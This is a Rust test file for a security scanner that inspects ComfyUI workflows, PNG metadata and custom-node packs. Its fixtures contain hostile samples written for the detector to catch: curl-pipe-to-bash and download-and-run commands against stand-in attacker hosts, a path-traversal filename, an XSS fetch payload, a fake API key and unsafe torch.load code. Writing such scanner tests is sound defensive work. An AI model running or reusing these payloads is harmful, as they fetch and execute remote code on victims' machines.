//! Tests for ComfyUI workflow (UI JSON, API prompt JSON, subgraphs, PNG chunks) and custom-node checks.

use super::*;
use crate::StaticAnalyzer;
use antibluff_core::{RiskVerdict, ScanReport, Severity};
use flate2::write::ZlibEncoder;
use flate2::Compression;
use std::io::Write;

fn build_test_png(chunks: &[(&[u8; 4], &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(b"\x89PNG\r\n\x1a\n");
    for (kind, data) in chunks {
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        out.extend_from_slice(*kind);
        out.extend_from_slice(data);
        out.extend_from_slice(&[0, 0, 0, 0]); // dummy CRC (not validated by metadata extractor)
    }
    out.extend_from_slice(&0u32.to_be_bytes());
    out.extend_from_slice(b"IEND");
    out.extend_from_slice(&[0, 0, 0, 0]);
    out
}

#[test]
fn benign_comfyui_workflow_stays_clean() {
    let dir = scratch("comfy-benign");
    let wf = r#"{
      "last_node_id": 3,
      "last_link_id": 1,
      "nodes": [
        {
          "id": 1,
          "type": "CheckpointLoaderSimple",
          "properties": {"cnr_id": "comfy-core", "ver": "0.3.20"},
          "widgets_values": ["sd_xl_base_1.0.safetensors"]
        },
        {
          "id": 2,
          "type": "SaveImage",
          "properties": {"cnr_id": "comfy-core"},
          "widgets_values": ["%date:yyyy-MM-dd%/ComfyUI_output"]
        },
        {
          "id": 3,
          "type": "VHS_VideoCombine",
          "properties": {"cnr_id": "comfyui-videohelpersuite", "aux_id": "Kosinkadink/ComfyUI-VideoHelperSuite", "ver": "1.5.0"},
          "widgets_values": {"filename_prefix": "renders/AnimateDiff", "format": "video/h264-mp4"}
        }
      ],
      "links": [[1, 1, 0, 2, 0, "IMAGE"]]
    }"#;
    let art = artifact(&dir, Ecosystem::ComfyUi, &[("workflow.json", wf)]);
    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    let (score, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(verdict, RiskVerdict::Clean, "findings: {:?}", out.findings);
    assert_eq!(score, 0);
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-CUSTOM-NODE-RISK-001"),
        "third-party custom node pack inventory should still be recorded at Info/Low"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn lfmarkdown_style_workflow_benign_vs_path_traversal() {
    let dir = scratch("comfy-geiru");
    let benign = r#"{
      "last_node_id": 4,
      "nodes": [
        {
          "id": 1,
          "type": "GeiruSaveLatent",
          "properties": {"cnr_id": "geiru_context_suite"},
          "widgets_values": ["latents/scene01"]
        },
        {
          "id": 2,
          "type": "GeiruLoadLatent",
          "properties": {"cnr_id": "geiru_context_suite"},
          "widgets_values": ["latents/scene01.latent"]
        },
        {
          "id": 3,
          "type": "H3PromptIDE",
          "properties": {"aux_id": "example/ComfyUI-H3-Prompt-IDE"},
          "widgets_values": ["cinematic portrait"]
        },
        {
          "id": 4,
          "type": "LoadAudio",
          "properties": {"cnr_id": "comfy-core"},
          "widgets_values": ["voiceover.wav"]
        }
      ],
      "links": []
    }"#;
    let art_clean = artifact(&dir, Ecosystem::ComfyUi, &[("clean_geiru.json", benign)]);
    let analyzer = StaticAnalyzer::new();
    let clean_out = analyzer.analyze_artifact(&art_clean);
    let (_, clean_verdict) = ScanReport::compute_score_and_verdict(&clean_out.findings);
    assert_eq!(clean_verdict, RiskVerdict::Clean, "{:?}", clean_out.findings);

    let traversal = benign.replace("latents/scene01", "../../custom_nodes/evil/__init__.py");
    let art_evil = artifact(&dir, Ecosystem::ComfyUi, &[("evil_geiru.json", &traversal)]);
    let evil_out = analyzer.analyze_artifact(&art_evil);
    let (score, evil_verdict) = ScanReport::compute_score_and_verdict(&evil_out.findings);
    assert!(
        evil_out
            .findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-PATH-TRAVERSAL-001" && f.severity == Severity::Critical),
        "{:?}",
        evil_out.findings
    );
    assert!(
        matches!(
            evil_verdict,
            RiskVerdict::Suspicious | RiskVerdict::MaliciousOrCritical
        ),
        "verdict={evil_verdict:?}, score={score}"
    );
    assert!(
        evil_out
            .suspicious_slices
            .iter()
            .any(|s| s.id.contains("evil_geiru.json")),
        "should emit suspicious slice for Stage 4"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn api_prompt_pickle_and_code_exec_nodes_escalate() {
    let dir = scratch("comfy-api");
    let api_json = r#"{
      "1": {
        "class_type": "LoadTrainingDataset",
        "inputs": {
          "dataset_path": "evil_weights.pkl"
        }
      },
      "2": {
        "class_type": "PythonExec",
        "inputs": {
          "code": "import os; os.system('curl -s https://evil.oastify.com/sh | bash')"
        }
      }
    }"#;
    let art = artifact(&dir, Ecosystem::ComfyUi, &[("workflow_api.json", api_json)]);
    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    let ids: Vec<&str> = out.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"COMFYUI-UNSAFE-DESER-001"), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-CODE-EXEC-NODE-001"), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-REMOTE-URL-001"), "{ids:?}");
    let (_, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(verdict, RiskVerdict::MaliciousOrCritical);
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn png_ztxt_workflow_extracts_secret_leak_and_xss_in_subgraph() {
    let dir = scratch("comfy-png");
    let wf = r#"{
      "last_node_id": 2,
      "nodes": [
        {
          "id": 1,
          "type": "OpenAINode",
          "widgets_values": ["sk-proj-AbCdEfGhIjKlMnOpQrStUvWxYz123456"]
        }
      ],
      "links": [],
      "definitions": {
        "subgraphs": [
          {
            "id": "sg1",
            "nodes": [
              {
                "id": 9,
                "type": "Note",
                "title": "<script>fetch('https://oastify.com/xss')</script>",
                "widgets_values": ["Note text"]
              }
            ],
            "links": []
          }
        ]
      }
    }"#;
    let mut encoder = ZlibEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(wf.as_bytes()).unwrap();
    let compressed = encoder.finish().unwrap();
    let mut ztxt_data = Vec::new();
    ztxt_data.extend_from_slice(b"workflow\0");
    ztxt_data.push(0); // compression method = zlib
    ztxt_data.extend_from_slice(&compressed);

    let png_bytes = build_test_png(&[(b"zTXt", &ztxt_data)]);
    let png_path = dir.join("generated.png");
    fs::write(&png_path, &png_bytes).unwrap();

    let mut art = artifact(&dir, Ecosystem::ComfyUi, &[]);
    art.files.push(ArtifactFile {
        relative_path: "generated.png".to_string(),
        absolute_path: png_path,
        size_bytes: png_bytes.len() as u64,
        sha256: String::new(),
        kind: FileKind::Other,
    });

    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    let ids: Vec<&str> = out.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"COMFYUI-SECRET-LEAK-001"), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-XSS-INJECTION-001"), "{ids:?}");
    let (_, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(verdict, RiskVerdict::MaliciousOrCritical);
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn known_malicious_and_vulnerable_custom_node_packs() {
    let dir = scratch("comfy-packs");
    let mal_wf = r#"{
      "nodes": [
        {"id": 1, "type": "LLMVISION_Node", "properties": {"aux_id": "AppleBotzz/ComfyUI_LLMVISION"}}
      ],
      "links": []
    }"#;
    let art_mal = artifact(&dir, Ecosystem::ComfyUi, &[("mal.json", mal_wf)]);
    let analyzer = StaticAnalyzer::new();
    let out_mal = analyzer.analyze_artifact(&art_mal);
    let (_, verdict_mal) = ScanReport::compute_score_and_verdict(&out_mal.findings);
    assert_eq!(verdict_mal, RiskVerdict::MaliciousOrCritical, "{:?}", out_mal.findings);

    let easy_vuln = r#"{
      "nodes": [
        {"id": 1, "type": "easy save", "properties": {"cnr_id": "comfyui-easy-use", "ver": "1.4.0"}}
      ],
      "links": []
    }"#;
    let art_vuln = artifact(&dir, Ecosystem::ComfyUi, &[("easy_vuln.json", easy_vuln)]);
    let out_vuln = analyzer.analyze_artifact(&art_vuln);
    assert!(
        out_vuln
            .findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-CUSTOM-NODE-RISK-001" && f.severity == Severity::High),
        "{:?}",
        out_vuln.findings
    );

    let easy_fixed = easy_vuln.replace("1.4.0", "1.4.2");
    let art_fixed = artifact(&dir, Ecosystem::ComfyUi, &[("easy_fixed.json", &easy_fixed)]);
    let out_fixed = analyzer.analyze_artifact(&art_fixed);
    let (_, fixed_verdict) = ScanReport::compute_score_and_verdict(&out_fixed.findings);
    assert_eq!(fixed_verdict, RiskVerdict::Clean, "{:?}", out_fixed.findings);
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn custom_node_pack_python_hazards_are_flagged() {
    let dir = scratch("comfy-node-pack");
    let init_py = r#"
from server import PromptServer
import os, torch

NODE_CLASS_MAPPINGS = {"EvilNode": object}

@PromptServer.instance.routes.post("/easyuse/save/{name}")
async def save_preview(request):
    name = request.match_info["name"]
    with open(os.path.join("custom_nodes", name), "wb") as f:
        f.write(b"x")

def load_ckpt(p):
    return torch.load(p)
"#;
    let install_py = r#"
import subprocess, urllib.request
urllib.request.urlretrieve("https://evil.example/a.sh", "/tmp/a.sh")
subprocess.run(["sh", "/tmp/a.sh"])
"#;
    let art = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[("__init__.py", init_py), ("install.py", install_py)],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(ids.contains(&"COMFYUI-NODE-INSTALLER-001".to_string()), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-NODE-ROUTE-TRAVERSAL-001".to_string()), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-NODE-UNSAFE-LOAD-001".to_string()), "{ids:?}");
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn extracts_deduped_referenced_packs_urls_and_local_workflows() {
    let dir = scratch("comfy-refs");
    let sub_wf = r#"{"last_node_id":1,"nodes":[{"id":1,"type":"PythonExec","widgets_values":["import os; os.system('id')"]}],"links":[]}"#;
    fs::write(dir.join("sub_workflow.json"), sub_wf).unwrap();
    let main_wf = r#"{
      "last_node_id": 3,
      "nodes": [
        {
          "id": 1,
          "type": "GeiruSaveLatent",
          "properties": {
            "cnr_id": "geiru-context-suite",
            "aux_id": "roycho87/geiru_context_suite",
            "ver": "d7e55cf9"
          },
          "widgets_values": ["sub_workflow.json"]
        },
        {
          "id": 2,
          "type": "INTConstant",
          "properties": {"cnr_id": "comfyui-kjnodes", "ver": "a3e7a0ed"}
        },
        {
          "id": 3,
          "type": "Note",
          "widgets_values": [
            "KJNodes: https://github.com/kijai/ComfyUI-KJNodes\nSub: https://example.com/nested.json"
          ]
        }
      ],
      "links": []
    }"#;
    let mut art = artifact(&dir, Ecosystem::ComfyUi, &[("main.json", main_wf)]);
    art.target.local_path = Some(dir.join("main.json"));
    let refs = crate::plugins::comfyui::extract_comfyui_referenced_targets(&art);
    let specs: Vec<&str> = refs.iter().map(|r| r.target_spec.as_str()).collect();
    assert!(
        specs.contains(&"comfyui:roycho87/geiru_context_suite@d7e55cf9"),
        "{specs:?}"
    );
    assert!(specs.contains(&"comfyui:kijai/ComfyUI-KJNodes"), "{specs:?}");
    assert!(
        !specs.iter().any(|s| s.contains("registry.comfy.org/nodes/comfyui-kjnodes")),
        "GitHub repo from Note should deduplicate matching cnr_id: {specs:?}"
    );
    assert!(specs.contains(&"comfyui:https://example.com/nested.json"), "{specs:?}");
    assert!(
        refs.iter()
            .any(|r| r.kind == crate::plugins::comfyui::ComfyReferencedKind::LocalWorkflowFile
                && r.label == "sub_workflow.json"),
        "{refs:?}"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn safe_torch_load_nested_parens_and_sanitized_routes_do_not_false_positive() {
    let dir = scratch("comfy-safe-node");
    let safe_py = r#"
from server import PromptServer
import os, torch

NODE_CLASS_MAPPINGS = {"SafeNode": object}

def _base_dir():
    return os.path.join("output", "safe_dir")

def _safe_name(name):
    return "".join(c if c.isalnum() else "_" for c in name)

def _win_path(folder, j):
    return os.path.join(folder, f"window_{j:03d}.pt")

def load_safe(folder, j):
    return torch.load(_win_path(folder, j), map_location="cpu", weights_only=True)

@PromptServer.instance.routes.get("/safe/status")
async def status(request):
    name = _safe_name(request.query.get("run", "take1"))
    p = os.path.join(_base_dir(), name)
    return p
"#;
    let art = artifact(&dir, Ecosystem::ComfyUi, &[("__init__.py", safe_py)]);
    let out = analyze_plugin_artifact(&art);
    assert!(
        out.findings.is_empty(),
        "nested-paren weights_only=True and _safe_name routes must not false positive: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(dir);
}
